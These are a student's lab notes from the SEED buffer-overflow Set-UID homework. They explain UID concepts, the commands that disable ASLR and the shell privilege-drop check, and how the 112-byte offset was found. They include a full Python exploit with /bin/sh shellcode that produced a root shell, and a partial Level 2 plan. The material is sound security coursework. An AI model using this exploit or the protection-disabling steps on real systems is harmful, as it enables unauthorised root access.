---
tags:
aliases:
created: 2025-12-05 11:30:10
modified: 2026-02-09 14:21:13
visit-later: true
parent:
uid:
---
# Homework 2

[Homework Link](https://seedsecuritylabs.org/Labs_20.04/Files/Buffer_Overflow_Setuid/Buffer_Overflow_Setuid.pdf)
## Environment Setup

### Distinction between Real UID and Effective UID
> **Real UID** identifies the user who launched the process, while **Effective UID** is the user identity the kernel uses to decide what that process is allowed to do (its active privileges).

### Why Effective UID is necessary

### Disabling Countermeasures
For the environment set up I am turning off the following countermeasures:
- **Address Space Randomisation**: Enables picking a randomly picks addressees to determine where the random heap and stack start. `sudo sysctl -w kernel.randomize_va_space=0`
- Soft link `/bin/sh` from `bin/dash` to `bin/zsh` because while *dash and bash*  have a security check to verify  "if running in SET-UID context, drop privileges to the real UID", *zsh* does not.
	- Ultimately this will allow the user to run with root privileges that it won't return the set the UID to the users. Meaning disabling this countermeasure will give us access to a root shell. However, this alone cannot cause this exploit to be successful which is where buffer overflow comes into play.
	- `$ sudo ln -sf /bin/zsh /bin/sh`

Other counter measure include: Stack Guard and Non-Executable Stack.

## Task 1: Getting Familiar with Shellcode
The primary purpose of buffer overflow is to inject malicious code into a target program so that code can be executed using the target program's privilege. Shell code is generally the language of choice for injected code. However, assembly code is considered the most effective.
### Compiling and running shellcode
![[Obsidian_Management/attachments/Pasted image 20251205174134.png|750]]
### Observations
After executing the shellcode and getting into a shell I checked whether the effective ID and user id are the same to find that there are no elevated privileges.
The make file had the `execstack` option enabled. This allows code s code to be executed from the stack; without this option, the program will fail because modern Linux architecture already has countermeasures in place to prevent code execution from the stack to specifically prevent buffer overflow attacks.
## Task 2: Understanding the Vulnerable Program
### Disabling Countermeasures
I had disable StackGuard and non-executable stack protections during compilation for the program to be executable on the stack.

### Compiling into Binary
After running the commands below the `stack` binary file was compiled and is ready to execute.
```bash[12/05/25]seed@VM:~/.../code$ gcc -DBUF_SIZE=100 -m32 -o stack -z execstack -fno-stack-protector stack.c
[12/05/25]seed@VM:~/.../code$ sudo chown root stack
[12/05/25]seed@VM:~/.../code$ sudo chmod 4755 stack 
[12/05/25]seed@VM:~/.../code$ 
```

![[Obsidian_Management/attachments/Pasted image 20251207160838.png|750]]

### Verifying Permission and ownership changes
![[Obsidian_Management/attachments/Pasted image 20251207161503.png|750]]
To correctly execute stack I had to:
1. Change ownership of the program to root
2. THEN change the permission to `4755` to enable the SET-UID bit

| Group     | Permisions                                                                                                                                                  |
| --------- | ----------------------------------------------------------------------------------------------------------------------------------------------------------- |
| **User**  | user can read, write, execute the program AND setuid bit ON. This means when a user executes the program UID will be the actual UID and EUID  will be root. |
| **Group** | group can read / execute                                                                                                                                    |
| **other** | others can read and execute                                                                                                                                 |

The reason this is significant is because the SETUID bit makes the whole program run with **effective UID = root**, a buffer overflow lets the attacker run their own code with root privileges.

**Additional Decoding:**
**1**: Number of hardlinks to file
**root**: Owner
**Seed**: User group (Each use has a primary group with their name)
**15908**: file size in Bytes

## Task 3: Launching Attack on 32-bit Program (Level 1)
### Finding buffer length and addresses
Next step is figuring out the distance between the buffer's starting position and the place where the return address is stored.  To do this I am compiling the target program with the debug flag. `-g`. This is already handled by the make file.

**Extended base pointer (ebp)**: stores the address of the top of the current stack frame
### Investigation 
![[Obsidian_Management/attachments/Pasted image 20251207171000.png|750]]
- From the above output I can see that the address: 
	- ebp is 0xfffcb08
	- &Buffer is 0xfffca9c
- The difference in between ebp and &Buffer is 6C == 108 bytes.
- I should also account for the length of the actual return address. Since the compile with the `-m32` flag, it uses 32 bit pointers and return addresses. Therefore the return add dress is 4 bytes long. This means the final length of the offset is **112** (108 + 4).


### Launching Attack
The biggest challenge I faced was finding the correct value to set for ret so I have to experiment a few times. I finally realised to correctly make the program jump into my NOP sled and shellcode after the overflow, I needed the overwritten return address (`ret`) to point **somewhere inside this range** not directly where I expect the return address to be.

#### Modified exploit.py
```python
#!/usr/bin/python3
import sys

# Replace the content with the actual shellcode
shellcode= (
  "\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f"
  "\x62\x69\x6e\x89\xe3\x50\x53\x89\xe1\x31"
  "\xd2\x31\xc0\xb0\x0b\xcd\x80" 
).encode('latin-1')

# Fill the content with NOP's
content = bytearray(0x90 for i in range(517)) 

##################################################################
# Put the shellcode somewhere in the payload
start = len(content) - len(shellcode)               # Change this number 
content[start:start + len(shellcode)] = shellcode

# Decide the return address value 
# and put it somewhere in the payload
ret    = 0xffffcbc8       # Change this number 
offset = 112              # Change this number 

L = 4     # Use 4 for 32-bit address and 8 for 64-bit address
content[offset:offset + L] = (ret).to_bytes(L,byteorder='little')
##################################################################

# Write the content to a file
with open('badfile', 'wb') as f:
  f.write(content)
```

#### Output
![[Obsidian_Management/attachments/Pasted image 20251207201104.png|750]]

The above output showes that I have successfully obtained access to a root shell while I am still using my real user account. After running both `./explot.py ` and `./stack` with the crafted `badfile`, I obtained a `#` prompt. `id -u` returned `0` (effective UID = root), while `id -ru` returned `1000` (my normal user). This shows that the exploit spawned a root shell via the setuid-root program(effective id is 0), while my real user identity remained unchanged (id 1000).

> My VM restarted once and that required that I run the commands `sudo sysctl -w kernel.randomize_va_space=0` `sudo ln -sf /bin/zsh /bin/sh` again for this to work


## Task 4: Launching Attack without Knowing Buffer Size (Level 2)

In Level 2 I am not allowed to know the exact buffer size, so I cannot rely on the precise distance from the buffer to the saved return address. This naturally makes this more challenging.  However, I do know the range of the buffer size is $\text{BUF\_SIZE} \in [100, 200]$. I only know that the buffer size lies in the range `BUF_SIZE ∈ [100, 200]`, which means the saved return address will end up somewhere in a corresponding range of offsets inside the 517-byte input, but I don’t know exactly where. Although, I am allowed to find the the buffer address to assist me in my computations. 

Instead of aiming for one precise offset (as I did in level 1), I will instead place my shellcode near the end of the 517-byte input and fill the earlier bytes with a NOP sled. I then pick a single return address that points somewhere into this NOP/shellcode region and repeat that address across many potential return-addresses in the payload. That way, for any BUF_SIZE between 100 and 200, the actual saved return address gets overwritten with my chosen value and execution slides through the NOPs into the shellcode.
### Getting buffer size for stack_L2_dbg
![[Obsidian_Management/attachments/Pasted image 20251207221504.png|750]]

To avoid this dependency, I placed the shellcode in an environment variable (`EGG`) with a large NOP sled and then used gdb only to obtain the address of `EGG` via `getenv("EGG")`. I then constructed `badfile` as 517 bytes of the same 32-bit address (the address of `EGG`) repeated. When `strcpy` overflows the buffer, it overwrites the saved return address with this value regardless of the exact buffer size between 100 and 200. When `bof` returns, execution jumps to the NOP sled in `EGG` and eventually reaches the shellcode, giving me a root shell. This uses a single payload that works for any buffer size in the given range without ever computing the actual buffer size.



### Modifying exploit.py
I call the variable `target_addr` because it is the address I want the CPU to jump to when `bof()` returns (i.e. the overwritten saved return address). `target_addr_bytes` is the 4-byte little-endian encoding of that address, which I write repeatedly into the payload so that one of those copies overwrites the real saved EIP, regardless of the exact buffer size.